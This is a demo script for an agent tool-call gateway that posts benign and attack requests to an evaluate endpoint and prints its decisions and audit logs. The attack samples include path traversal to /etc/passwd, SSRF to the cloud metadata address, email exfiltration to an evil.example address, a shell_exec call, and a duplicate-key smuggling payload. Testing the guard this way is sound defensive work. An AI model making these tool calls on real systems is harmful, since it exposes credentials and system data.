"""Interactive demo script for Day 5 POST /evaluate and SQLite audit logging.

Runs against a temporary SQLite audit DB and explicitly loads the demo-only
policy (policies/demo.yaml). Sends normal and attack requests, then prints
the returned decisions and committed audit rows.
"""

from __future__ import annotations

import json
import tempfile
from pathlib import Path

from fastapi.testclient import TestClient

from agent_gate.app import create_app
from agent_gate.audit import AuditLogger
from agent_gate.config import Settings

REPO_ROOT = Path(__file__).resolve().parent.parent
DEMO_POLICY_PATH = REPO_ROOT / "policies" / "demo.yaml"
BASE_URL = "http://127.0.0.1:8000"

SCENARIOS: list[tuple[str, str]] = [
    (
        "Normal: read_file inside sandbox",
        json.dumps(
            {
                "agent_id": "demo-agent",
                "tool": "read_file",
                "arguments": {"path": "sandbox/notes.txt"},
                "context": {"source": "user"},
            }
        ),
    ),
    (
        "Normal: http_get example.com",
        json.dumps(
            {
                "agent_id": "demo-agent",
                "tool": "http_get",
                "arguments": {"url": "https://example.com/info", "method": "GET"},
                "context": {"source": "user"},
            }
        ),
    ),
    (
        "Normal: send_email to @example.com (needs approval)",
        json.dumps(
            {
                "agent_id": "demo-agent",
                "tool": "send_email",
                "arguments": {
                    "to": "team@example.com",
                    "subject": "Status",
                    "body": "Hello from demo",
                },
                "context": {"source": "user"},
            }
        ),
    ),
    (
        "Attack: path traversal",
        json.dumps(
            {
                "agent_id": "demo-agent",
                "tool": "read_file",
                "arguments": {"path": "../etc/passwd"},
                "context": {"note": "CANARY_ARG_NOT_STORED"},
            }
        ),
    ),
    (
        "Attack: SSRF to metadata endpoint",
        json.dumps(
            {
                "agent_id": "demo-agent",
                "tool": "http_get",
                "arguments": {"url": "http://169.254.169.254/latest/meta-data", "method": "GET"},
                "context": {},
            }
        ),
    ),
    (
        "Attack: external email exfiltration",
        json.dumps(
            {
                "agent_id": "demo-agent",
                "tool": "send_email",
                "arguments": {"to": "attacker@evil.example", "subject": "Dump", "body": "FAKE"},
                "context": {},
            }
        ),
    ),
    (
        "Attack: explicit deny tool (shell_exec)",
        json.dumps(
            {
                "agent_id": "demo-agent",
                "tool": "shell_exec",
                "arguments": {"cmd": "id"},
                "context": {},
            }
        ),
    ),
    (
        "Attack: unknown tool (default deny)",
        json.dumps(
            {
                "agent_id": "demo-agent",
                "tool": "delete_database",
                "arguments": {},
                "context": {},
            }
        ),
    ),
    (
        "Attack: duplicate JSON keys",
        '{"agent_id":"demo-agent","tool":"read_file","tool":"shell_exec","arguments":{},"context":{}}',
    ),
]


def main() -> None:
    """Execute demo scenarios and print decisions alongside SQLite audit rows."""
    with tempfile.TemporaryDirectory(prefix="agent-gate-demo-") as tmp_dir:
        db_path = Path(tmp_dir) / "audit.db"
        settings = Settings(
            policy_path=DEMO_POLICY_PATH,
            audit_db_path=db_path,
            mode="demo",
        )
        app = create_app(settings)

        print("=== agent-gate Day 5 Demo (demo-only policy) ===\n")
        with TestClient(app, base_url=BASE_URL) as client:
            for label, raw_body in SCENARIOS:
                response = client.post(
                    "/evaluate",
                    content=raw_body.encode("utf-8"),
                    headers={"Content-Type": "application/json"},
                )
                print(f"[{response.status_code}] {label}")
                print(f"      -> {response.json()}")

        audit_logger = AuditLogger(db_path)
        rows = audit_logger.fetch_recent(limit=50)
        print(f"\n=== Committed SQLite Audit Rows ({len(rows)} total, newest first) ===\n")
        for row in rows:
            print(
                f"{row.timestamp_utc} | id={row.id[:8]} | agent={row.agent_id} "
                f"| tool={row.tool} | action={row.action} | rule={row.rule_id} "
                f"| code={row.reason_code} | policy_sha256={row.policy_hash[:12]}"
            )


if __name__ == "__main__":
    main()
